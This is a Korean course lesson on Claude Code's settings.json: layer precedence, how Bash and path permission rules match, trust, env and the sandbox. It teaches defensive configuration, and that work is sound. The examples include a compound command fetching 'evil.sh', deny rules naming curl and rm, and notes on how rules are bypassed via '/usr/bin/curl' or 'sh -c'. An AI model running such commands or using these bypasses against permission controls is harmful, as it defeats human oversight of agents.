---
title: "settings.json과 권한 규칙"
summary: "Claude Code가 직접 집행하는 설정 파일의 계층과 우선순위, allow·ask·deny 규칙이 실제 명령·경로·도메인에 어떻게 일치하는지, 환경 변수와 샌드박스까지 공식 문서의 규칙대로 익힙니다. 마지막에는 팀용 .claude/settings.json을 작성하고, 문서의 매칭 방식을 구현한 채점기로 도구 호출 시나리오마다 판정이 맞는지 검증합니다."
duration: 55
level: 중급
tags: [claude-code, settings, permissions, sandbox, env]
requiresKey: false
objectives:
  - 사용자·프로젝트·로컬·관리형 설정 파일과 --settings의 우선순위, 목록이 합쳐지는 방식을 설명할 수 있다
  - Bash 규칙의 와일드카드·복합 명령·래퍼 처리를 근거로 어떤 명령이 일치하는지 예측할 수 있다
  - Read·Edit 규칙의 네 가지 경로 기준(//, ~/, /, 상대)과 깊이 규칙을 구분해 쓸 수 있다
  - 워크스페이스 신뢰, env 블록, 샌드박스가 권한 규칙과 어떻게 맞물리는지 설명할 수 있다
  - 요구 사항을 만족하는 팀용 .claude/settings.json을 작성하고 시나리오로 검증할 수 있다
---

## 왜 필요한가요?

[앞 강의](/courses/claude/03-customize/01-claude-md-memory)의 CLAUDE.md는 Claude에게 **부탁**하는 파일이었습니다. 이번에는 Claude Code가 **집행**하는 파일, `settings.json`을 다룹니다.

[에이전트 루프와 권한](/courses/claude/01-getting-started/03-agent-loop-permissions)에서 deny → ask → allow 평가 순서를 배웠습니다. 실무에서 사고는 그 순서가 아니라 **규칙이 무엇에 일치하는지**를 잘못 알 때 납니다. 몇 가지 장면을 봅시다.

- `Bash(git * main)`을 허용했더니 `git push origin main`도 묻지 않고 실행됩니다.
- 사용자 설정에 `Read(/secrets/**)`를 deny로 두었는데 프로젝트의 `secrets/` 폴더가 여전히 읽힙니다.
- 팀 저장소에 커밋한 allow 규칙이 새로 합류한 팀원에게는 동작하지 않습니다.

세 가지 모두 공식 문서에 이유가 적혀 있습니다. 이 강의는 그 규칙을 하나씩 확인하고, 마지막에 직접 구현된 채점기로 여러분의 설정을 검증합니다.

## 핵심 개념 1: 설정 파일의 계층과 우선순위

Claude Code는 네 개의 설정 파일과 관리형 설정을 읽습니다.

| 범위 | 파일 | 영향 대상 | 쓰임 |
|---|---|---|---|
| 사용자 | `~/.claude/settings.json` | 나, 이 기계의 모든 프로젝트 | 테마, 기본 모델, 개인 권한 규칙 |
| 공유 프로젝트 | `.claude/settings.json` | 이 폴더에서 일하는 모두 (커밋해서 공유) | 팀 권한, 훅, 플러그인, 프로젝트 환경 변수 |
| 로컬 프로젝트 | `.claude/settings.local.json` | 나, 이 프로젝트만 | 개인 예외, 공유 전 시험 |
| 관리형 | `managed-settings.json`, MDM, 서버 관리형 | 조직이 배포한 모두 | 보안 정책, 컴플라이언스 |

같은 키가 여러 곳에 있으면 **높은 층의 값**이 이깁니다. 높은 쪽부터 관리형 → 명령줄(`--settings`) → 로컬 프로젝트 → 공유 프로젝트 → 사용자 순입니다.

```mermaid
flowchart TB
    M["관리형 설정 (아무것도 덮어쓰지 못함)"] --> C["--settings (이번 세션만)"]
    C --> L[".claude/settings.local.json"]
    L --> P[".claude/settings.json"]
    P --> U["~/.claude/settings.json"]
```

단, **목록은 덮어쓰지 않고 합칩니다.** `permissions.allow`를 사용자·프로젝트·로컬 파일에 각각 쓰면 세 목록이 모두 적용됩니다. 그래서 권한 규칙에는 "층"보다 **평가 순서**가 중요합니다. 사용자 설정이 allow하고 프로젝트 설정이 deny하면 deny가 이깁니다. 거꾸로 사용자 deny는 프로젝트 allow를 막습니다. 로컬 파일에 저장된 "Yes, and don't ask again" allow 규칙도 프로젝트의 ask 규칙을 이기지 못합니다.

몇 가지 실무 사실을 함께 기억합니다.

- **엄격한 JSON입니다.** `//` 주석이나 끝의 쉼표는 문법 오류이고, 다음 시작 때 Settings Error로 보고됩니다. 잘못된 권한 규칙 하나 같은 개별 항목 오류는 Settings Warning으로 그 항목만 건너뜁니다.
- 파일 맨 위에 `"$schema": "https://json.schemastore.org/claude-code-settings.json"`을 두면 편집기에서 자동 완성과 검증을 받습니다.
- 대부분의 수정은 재시작 없이 반영됩니다(권한, 훅 포함). `model`, `effortLevel`처럼 시작 때만 읽는 키는 `/model`, `/effort`로 세션 중에 바꿉니다.
- `/status`의 `Setting sources` 줄에서 실제로 로드된 파일을, `claude doctor`로 거부된 항목을 확인합니다.
- 일부 키는 저장소 파일에서 효과가 없습니다. 예를 들어 `permissions.defaultMode`의 `auto`와 `bypassPermissions`는 프로젝트·로컬 설정에서 적용되지 않으므로 사용자·관리형 설정이나 `--permission-mode`로 지정합니다.

▶ 오른쪽 IDE의 `examples/01_settings_layers.py` 를 실행해 보세요. 다섯 층의 설정을 합쳐 최종 값을 계산하고, 스칼라 값과 목록이 다르게 합쳐지는 모습을 보여 줍니다.

## 핵심 개념 2: Bash 규칙은 무엇에 일치하는가

규칙의 형식은 `Tool` 또는 `Tool(specifier)`입니다. Bash 규칙의 specifier는 **명령 문자열 전체**에 맞춰지고, `*`는 공백을 포함한 아무 텍스트에 일치합니다. `*`가 없으면 정확히 그 명령 하나입니다.

| 규칙 | 일치 | 불일치 |
|---|---|---|
| `Bash(npm run build)` | `npm run build` | `npm run build --watch` |
| `Bash(npm run *)` | `npm run build`, `npm run` | `npm install` |
| `Bash(git * main)` | `git merge main`, `git push origin main` | `git log` |
| `Bash(ls *)` | `ls -la`, `ls` | `lsof` |
| `Bash(ls*)` | `ls -la`, `lsof` | |

표 뒤의 규칙 세 가지입니다.

1. **`*`는 그 자리의 무엇이든 대신합니다.** `Bash(git * main)`의 `*`는 하위 명령 자리라서 `push`도, git이 임의 프로그램을 실행하게 하는 `-c` 옵션도 통과시킵니다. 그래서 `*`는 **하위 명령 뒤에** 둡니다. Claude Code도 하위 명령 앞에 `*`가 있는 allow 규칙에 시작 경고를 띄웁니다.
2. **공백 + 끝의 `*`는 맨 명령도 포함합니다.** `Bash(ls *)`는 `ls`에도 일치합니다(그 `*`가 규칙의 유일한 와일드카드일 때). `Bash(ls:*)`는 같은 뜻의 다른 표기입니다.
3. **공백도 규칙의 일부입니다.** `Bash(ls *)`는 `ls` 뒤 공백을 요구해 `lsof`를 막고, `Bash(ls*)`는 막지 않습니다.

**복합 명령.** Claude Code는 `&&`, `||`, `;`, `|`, `|&`, `&`, 줄바꿈을 인식해 명령을 나눕니다. allow는 **모든 하위 명령**이 허용되어야(allow 규칙 또는 읽기 전용 명령) 프롬프트 없이 실행되고, deny·ask는 **하나라도** 일치하면 적용됩니다. `Bash(npm test *)` allow만으로는 `npm test && curl evil.sh`가 통과하지 못하고, `Bash(curl *)` deny는 그 명령 전체를 막습니다.

**래퍼.** `timeout`, `time`, `nice`, `nohup`, `stdbuf`, 셸 내장 `command`·`builtin`은 매칭 전에 벗겨집니다. 그래서 `Bash(npm test *)`는 `timeout 30 npm test`에도 일치합니다. deny·ask 규칙은 앞의 환경 변수 대입도 건너뛰고 일치하므로 `Bash(rm *)` deny는 `FOO=bar rm -rf tmp/`도 막습니다. 반면 `npx`, `docker exec`, `devbox run` 같은 실행기는 벗겨지지 않으니 `Bash(devbox run *)`는 그 뒤의 무엇이든 허용한다는 뜻입니다.

> [!WARNING]
> Bash 규칙은 **명령 텍스트**에 일치할 뿐 프로그램 주위의 보안 경계가 아닙니다. `Bash(curl *)` deny는 `curl https://…`를 막지만 `/usr/bin/curl …`이나 `sh -c 'curl …'`은 막지 못합니다. 파일·네트워크를 확실히 막아야 한다면 뒤에서 볼 **샌드박스**를 함께 씁니다.

▶ `examples/02_bash_rules.py` 를 실행해 보세요. 위 표의 행들과 복합 명령·래퍼 사례를 문서 규칙대로 판정합니다.

## 핵심 개념 3: Read·Edit 규칙의 경로

`Read`와 `Edit` 규칙은 **gitignore 패턴 문법**을 쓰고, 경로의 기준점이 네 가지입니다.

| 패턴 | 뜻 | 예 |
|---|---|---|
| `//path` | 파일 시스템 루트부터의 절대 경로 | `Read(//Users/alice/secrets/**)` |
| `~/path` | 홈 디렉터리부터 | `Read(~/.zshrc)` |
| `/path` | **설정 파일의 기준 디렉터리**부터 | 프로젝트 설정의 `Edit(/src/**/*.ts)` |
| `path`, `./path` | 현재 디렉터리부터 | `Read(*.env)` |

가장 흔한 함정이 세 번째 행입니다. 슬래시 하나로 시작하는 `/Users/alice/file`은 절대 경로가 **아닙니다**. 프로젝트 설정에서는 주 작업 디렉터리, 사용자 설정(`~/.claude/settings.json`)에서는 `~/.claude` 기준입니다. 그래서 사용자 설정의 `Read(/secrets/**)`는 프로젝트의 `secrets/`가 아니라 `~/.claude/secrets/**`를 막습니다. 모든 프로젝트에 적용할 사용자 규칙은 `//`나 `~/`로 씁니다.

**얼마나 깊이 일치하는가.**

- 슬래시 없는 파일 이름은 gitignore처럼 **모든 깊이**에 일치합니다. `Read(.env)`와 `Read(**/.env)`는 같습니다.
- 디렉터리 한 단계짜리 패턴 `secrets/**`는 규칙 종류에 따라 다릅니다. **allow**에서는 `<cwd>/secrets`만, **deny·ask**에서는 어느 깊이의 `secrets` 디렉터리든 일치합니다.
- 그 밖의 모양(`/src/**`, `src/components/**`)은 모든 종류에서 고정된 위치에만, `**/src/**`는 모든 깊이에 일치합니다.

**덧붙여 알아 둘 것.**

- `Read` deny는 같은 경로의 `Edit`·`Write`(새 파일 생성 포함)도 막습니다.
- `Write(path)`, `Grep(path)`, `Glob(path)` 규칙은 받아들여지지만 **아무것에도 일치하지 않습니다.** 파일 쓰기는 `Edit(...)`, 검색은 `Read(...)`로 씁니다.
- deny 목록에서 `!`로 시작하는 패턴은 같은 파일의 앞선 상대 경로 규칙에서 예외를 뚫습니다. `Read(.env.*)` 다음의 `Read(!.env.example)`은 `.env.example`만 다시 엽니다.
- Read deny는 `cat .env` 같은 흔한 읽기 명령에도 적용되지만, 파일을 직접 여는 Python 스크립트까지 잡지는 못합니다.

▶ `examples/03_path_rules.py` 를 실행해 보세요. 같은 규칙이 allow일 때와 deny일 때 `vendor/pkg/src/lib.js`에 대해 다르게 판정되는 공식 문서의 표를 재현합니다.

## 핵심 개념 4: 그 밖의 도구 규칙

- **WebFetch**: `WebFetch(domain:example.com)`은 그 호스트만, `WebFetch(domain:*.example.com)`은 모든 깊이의 하위 도메인만(정점 도메인 제외) 일치합니다. 대소문자는 구분하지 않습니다. 맨 `WebFetch` allow는 모든 URL을 허용합니다. WebFetch를 막아도 `curl`은 막히지 않는다는 점을 기억하세요.
- **MCP**: `mcp__<server>__*` 또는 `mcp__<server>`는 그 서버의 모든 도구, `mcp__<server>__<tool>`은 도구 하나입니다. deny·ask에서 `mcp__*`는 모든 MCP 도구입니다.
- **Agent·Skill**: `Agent(Explore)`는 서브에이전트, `Skill(deploy *)`는 인자와 함께 호출된 스킬에 일치합니다.
- **입력 매개변수**: deny·ask 규칙은 `Agent(model:opus)`, `Bash(run_in_background:true)`처럼 내장 도구의 최상위 매개변수 값에 일치할 수 있습니다. 단 `command`, `file_path`, `url` 같은 주 내용 필드는 이 방식으로 쓸 수 없고(`Bash(command:rm *)`는 무시되며 경고), 각 도구의 원래 문법을 씁니다.

## 핵심 개념 5: 신뢰, 환경 변수, 샌드박스

**워크스페이스 신뢰.** 커밋된 `.claude/settings.json`의 `permissions.allow`와 `additionalDirectories`는 능력을 **늘리기** 때문에, 각 팀원이 그 폴더의 신뢰 대화상자를 수락한 뒤에만 적용됩니다. deny·ask는 제한만 하므로 바로 적용됩니다. "팀원에게만 allow가 안 먹는다"는 증상의 첫 번째 원인입니다. 반대로 **훅과 `env` 블록은 신뢰 전에도 사용**되므로(특히 `claude -p`), 남이 만든 저장소에서 `claude -p`를 돌리기 전에는 `--setting-sources user`나 `--bare`를 검토합니다.

**env 블록.** 설정 파일의 `env` 키에 쓴 값은 실행 방법과 상관없이 Claude Code의 환경에 들어갑니다. 값은 셸을 거치지 않으므로 `~`나 `$HOME`이 그대로 남습니다. 경로는 절대 경로로 씁니다.

```json
{
  "$schema": "https://json.schemastore.org/claude-code-settings.json",
  "env": {
    "TZ": "UTC",
    "BASH_DEFAULT_TIMEOUT_MS": "300000"
  }
}
```

**샌드박스.** 샌드박스는 Claude가 실행하는 셸 명령과 그 자식 프로세스의 파일·네트워크 접근을 **운영체제 수준**에서 제한합니다(macOS·Linux·WSL2). 기본은 꺼져 있고 `/sandbox`나 `"sandbox": {"enabled": true}`로 켭니다. 쓰기는 작업 디렉터리와 임시 디렉터리로 제한되고, 네트워크는 허용한 도메인만 프록시를 통과합니다. 권한 규칙의 `Read` deny와 `WebFetch(domain:…)` 규칙도 샌드박스 설정에 합쳐집니다.

> [!IMPORTANT]
> 샌드박스는 셸 명령만 감쌉니다. Read·Edit 같은 내장 파일 도구, 훅, MCP 서버, 상태줄 명령은 샌드박스 밖에서 여러분의 권한으로 실행되고 권한 규칙의 통제를 받습니다. 또 샌드박스 경로는 `/tmp/build`가 절대 경로이고 `~/.kube`가 홈 기준이라, 권한 규칙의 `//`·`/` 표기와 다릅니다.

## 실무에서는

**규칙은 위치가 대상을 정합니다.** 팀 모두에게 적용할 것은 `.claude/settings.json`, 나만의 예외는 `.claude/settings.local.json`(Claude Code가 처음 쓸 때 전역 git excludes에 추가), 모든 프로젝트에 적용할 개인 규칙은 `~/.claude/settings.json`, 누구도 끌 수 없어야 하는 보안 정책은 관리형 설정입니다.

**강제하는 집합은 작게.** 모든 deny 규칙은 가끔 엉뚱하게 발동하고 누군가 유지보수해야 합니다. 마흔 개쯤 쌓였다면 대부분은 Claude가 스스로 판단해도 될 선호입니다.

**넓은 allow는 하위 명령까지 적습니다.** `Bash(pnpm *)`는 `pnpm test`뿐 아니라 `pnpm add 아무-패키지`도 허용합니다. 매일 쓰는 명령만 `Bash(pnpm test *)`, `Bash(pnpm lint)`처럼 좁게 허용합니다.

**보안 경계는 겹으로.** 비밀 파일은 `Read` deny, 네트워크 도구는 `Bash(curl *)` deny로 Claude가 흔히 쓰는 경로를 막고, 정말로 넘으면 안 되는 선은 샌드박스와 함께 둡니다. 이 조합의 운영은 [보안](/courses/claude/07-team-security-trends/01-security) 강의에서 다시 다룹니다.

## 과제

`exercise/SCENARIO.md`의 요구 사항대로 orders-api 팀의 `exercise/.claude/settings.json`을 고쳐 쓰세요. 지금 파일은 JSON으로는 올바르지만 규칙이 엉망입니다(`bypassPermissions`, 너무 넓은 `Bash(pnpm *)`, 절대 경로처럼 쓴 단일 슬래시, 일치하지 않는 `Write(...)` 규칙 등).

`check.py`는 두 단계로 채점합니다.

1. **형식**: 엄격한 JSON인지, 규칙이 `Tool` 또는 `Tool(내용)` 형식인지, 저장소 파일에서 효과가 없는 값이나 아무것에도 일치하지 않는 규칙을 쓰지 않았는지
2. **판정**: 30여 개의 도구 호출(Bash 명령, 파일 읽기·수정, URL 가져오기)을 이 강의에서 본 문서의 매칭 방식대로 평가해 deny·ask·allow·기본(프롬프트) 중 기대한 결과가 나오는지

실패 메시지가 어느 호출이 왜 틀렸는지 알려 줍니다.

## 정리

- 설정은 관리형 → `--settings` → 로컬 → 프로젝트 → 사용자 순으로 우선하지만, 권한 목록은 합쳐지고 deny → ask → allow 순으로 평가됩니다.
- Bash 규칙의 `*`는 공백을 포함한 무엇이든 대신합니다. 하위 명령 뒤에 두고, 복합 명령은 모든 부분이 허용되어야 통과합니다.
- 경로 규칙의 `/`는 절대 경로가 아니라 설정 파일 기준입니다. 절대 경로는 `//`, 홈은 `~/`입니다.
- 커밋한 allow 규칙은 신뢰 후에만, deny·ask는 즉시 적용됩니다. 훅과 env는 신뢰 전에도 동작합니다.
- 규칙은 명령 텍스트에 일치할 뿐이므로, 넘으면 안 되는 선은 샌드박스와 함께 지킵니다.

## 다음 강의 예고

다음 강의 [Skills와 슬래시 커맨드](/courses/claude/03-customize/03-skills-commands)에서는 CLAUDE.md에서 덜어 낸 "절차"를 담을 곳, 스킬을 만듭니다. SKILL.md 프런트매터, Claude가 스스로 꺼내 쓰게 만드는 description 설계, 인자 치환, 번들 스크립트와 `allowed-tools`를 다룹니다.

## 더 읽을거리

- [Settings files and precedence](https://code.claude.com/docs/en/settings)
- [Configure permissions — rule syntax, Bash, Read/Edit, WebFetch, MCP](https://code.claude.com/docs/en/permissions)
- [All settings — settings reference](https://code.claude.com/docs/en/settings-reference)
- [Environment variables — env block](https://code.claude.com/docs/en/env-vars)
- [Configure the sandboxed Bash tool](https://code.claude.com/docs/en/sandboxing)
- [Best practices — Limit access with permission rules and the sandbox](https://code.claude.com/docs/en/best-practices)
